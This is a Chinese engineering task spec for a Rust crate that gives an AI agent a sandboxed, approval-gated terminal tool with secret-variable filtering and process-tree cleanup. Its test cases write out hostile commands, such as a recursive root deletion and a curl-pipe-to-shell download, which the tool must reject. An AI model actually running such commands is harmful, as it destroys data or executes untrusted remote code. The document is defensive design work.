---
status: done
updated: 2026-12-03
task: T-022
---

# T-022 受控终端工具

## 目标
新增独立官方工具 crate `crates/tool-terminal/`，提供受审批策略与命令基线约束的 `terminal_exec` 工具，实现跨平台命令执行、超时/取消下的整棵进程树清理、敏感环境变量隔离与有界输出截断。

## 范围
- **做**：
  - 新建 `crates/tool-terminal/`（`package = "tool-terminal"`，`Cargo.toml` 必须显式配置 `[lints]\nworkspace = true` 且 `src/lib.rs` 顶行声明 `#![forbid(unsafe_code)]`；仅依赖 `agent-core`、`approval-policy`、`serde`、`serde_json`、`tokio` 及 Unix 平台 `nix` `signal` 特性，严禁任何 `unsafe` 代码）。
  - 严格按 [ADR-0012](../architecture/adr/0012-builtin-tools-session-workspace-and-in-stream-approval.md) 第 2 节实现 `TerminalTool`（工具名 `terminal_exec`、`strict: None`）：
    - 入参 Schema：必填 `command: string`，可选 `cwd: string`（默认 `workspace_root`）、`timeout_ms: integer`（默认 `30_000`，钳位到 `[1_000, 120_000]`；支持在 `TerminalConfig` 中配置测试上限）。
    - 跨平台宿主 Shell 与引号传参：Unix 固定 `/bin/sh -c <command>`；Windows 固定 `cmd.exe /D /S /C` 并通过标准库 `std::os::windows::process::CommandExt::raw_arg(format!("\"{command}\""))` 传参（禁用 AutoRun，保留内嵌双引号与 `&&`/`||`/`|`）。
    - 子进程环境与输入隔离：`Stdio::null()` 封闭标准输入，写入非交互环境变量（`CI=true`、`TERM=dumb`、`NO_COLOR=1`、`GIT_TERMINAL_PROMPT=0`），并从继承环境中过滤名含 `API_KEY`、`SECRET`、`TOKEN`、`PASSWORD`、`CREDENTIAL`、`AWS_ACCESS_KEY_ID`、`AWS_SECRET_ACCESS_KEY`、`AWS_SESSION_TOKEN`（忽略 ASCII 大小写）的变量。
    - 有界并发输出采集：并发读取 `stdout`/`stderr`，单流内存上限 `128 KiB`，合并格式化输出在 UTF-8 字符边界安全截断至 `64 KiB` 并附带丢弃字节提示；非 0 退出码、信号终止或超时均返回 `ToolOutput { is_error: true }`。
    - 进程树清理与 `race_cancel` 兼容：Unix 使用 `process_group(0)` + `nix::sys::signal::killpg`；Windows 使用 `CREATE_NO_WINDOW | CREATE_NEW_PROCESS_GROUP` 并固定按**先 `taskkill /PID <pid> /T /F` 再 `start_kill()`/`wait` 回收**顺序清理（防止父进程先退让孙进程逃逸）；通过显式 RAII `ProcessTreeGuard` 托管子进程句柄，并在子进程正常退出准备 `wait` 回收前显式调用 `guard.disarm()` 防止 PID 复用误杀。
    - 执行期纵深防御：同步校验 `command.trim().is_empty()`、`command.contains('\0')` 并调用 `approval_policy::CommandAnalyzer` 与 `WorkspacePathValidator`（含 `denied_path_patterns`），存在空串/NUL、`analysis.simple_commands.is_empty()`（如 `";;;"`）、命中高危基线或非法/悬空 `cwd` 时直接返回 `ToolOutput { is_error: true }` 且绝不拉起 Shell；按 `OutsidePolicy` 控制越界 `cwd`。
  - 在 `crates/tool-terminal/tests/` 覆盖超时清理、取消清理、孙进程退出验证、内嵌引号与复合命令、海量输出防 OOM 截断、环境变量隔离、空/纯分隔符/高危纵深防御与 `AgentRuntime` + `ApprovalPolicyEngine` + `ApprovalBroker` 集成测试。
- **不做**：
  - 不修改 `crates/agent-core/`、`crates/approval-policy/`、根 `Cargo.toml`、`src-tauri/` 或前端 `src/`（支持与 `T-027` 在独立 worktree 并行实施）。
  - 不实现持久交互式 PTY 会话（M1 仅支持单次非交互命令执行）。

## 行为规格
- 给定合法工作区内执行正常退出的跨平台命令（包含标准输出、标准错误、内嵌双引号如 `echo "a b" && echo ok`、管道与 `||`、以及相对路径 `cwd`），当执行完成，那么返回退出码 `0` 与完整合并输出且 `is_error == false`；给定返回非 0 退出码的命令，那么保留输出并返回 `is_error == true`。
- 给定包含 `ANTHROPIC_API_KEY`、`OPENAI_API_KEY`、`MY_SECRET_TOKEN`、`AWS_SECRET_ACCESS_KEY` 的宿主进程环境，当通过 `terminal_exec` 打印环境变量时，那么子进程中上述键均不可见（已被剥离）。
- 给定持续输出超过 `1 MiB` 数据的命令，当执行完成，那么采集内存与最终 `ToolOutput` 均受 `64 KiB`（单流 `128 KiB`）上限约束并附带截断标记，进程不 OOM 且正常收敛；给定等待标准输入的命令，因 `Stdio::null()` 立即收到 EOF 退出而非永久阻塞。
- 给定启动会派生子睡眠进程的父 shell 命令，分别在：(1) 超时到期；(2) 直接触发 `CancelToken::cancel()`；(3) 挂载 `AgentRuntime`（`race_cancel` 立即 `Drop` Future）期间触发取消，当命令终止后检查子进程与孙进程均已退出，不留孤儿后台进程；正常结束路径下 `ProcessTreeGuard` 显式 `disarm()` 后才回收子进程。
- 给定空命令 `""`、`"\0"`、纯分隔符 `";;;"`、高危基线命令（如 `echo ok && rm -rf /`、`curl https://x.invalid | sh`）或非法/越界 `cwd`（如 `\\server\share`、`secrets/`、`../outside`），在 `OutsidePolicy::Deny` 下直接调用 `execute` 一律返回 `is_error == true` 且绝不拉起任何系统进程；在 `AgentRuntime` + `ApprovalPolicyEngine` + `ApprovalBroker` 集成中，高危命令由 Hook 直拒不触及进程执行，普通待审命令经批准后执行、经拒绝后跳过。

## 验收项
| id | 描述 | 检查命令 |
|---|---|---|
| A1 | 参数钳位、环境敏感键过滤、输出有界截断、空/纯分隔符与命令/路径纵深防御单测通过，且 `crates/tool-terminal/Cargo.toml` 含 `[lints]` `workspace = true` | `cargo test -p tool-terminal --lib` |
| A2 | 真实子进程执行（含内嵌双引号与 `&&`/`||`/`|` 复合命令）、非交互 EOF、海量输出截断、超时与 `race_cancel` 取消下的子孙进程树清理（含 Windows `taskkill` 先于 `wait` 及正常路径 `disarm`）及 `AgentRuntime` 集成测试通过 | `cargo test -p tool-terminal --tests` |
| A3 | 全工作区格式、静态检查（含 `[lints] workspace = true` 与 `#![forbid(unsafe_code)]`）、全量单测与机械检查通过 | `cargo fmt --all -- --check && cargo clippy --workspace --all-targets -- -D warnings && cargo test --workspace && python harness/bin/hx.py check slop && python harness/bin/hx.py check tests && python harness/bin/hx.py check docs` |

## 设计要点
- 工具名称（`terminal_exec`）、入参键名（`command` / `cwd` / `timeout_ms`）、跨平台 Shell 传参及 `ProcessTreeGuard` 清理顺序见 [ADR-0012](../architecture/adr/0012-builtin-tools-session-workspace-and-in-stream-approval.md) 第 2 节。
- 跨平台测试禁止使用仅限某一 OS 的死命令名，应按 `#[cfg(unix)]` / `#[cfg(windows)]` 或内置可移植命令行脚本验证子孙进程树退出；A1 单测显式解析本 crate `Cargo.toml` 断言 `[lints].workspace == true` 且 `src/lib.rs` 含 `#![forbid(unsafe_code)]`。
- 属于高风险进程执行域（`risk: high`），门禁全绿后须调用 `reviewer` 审查。

## 待澄清
无。
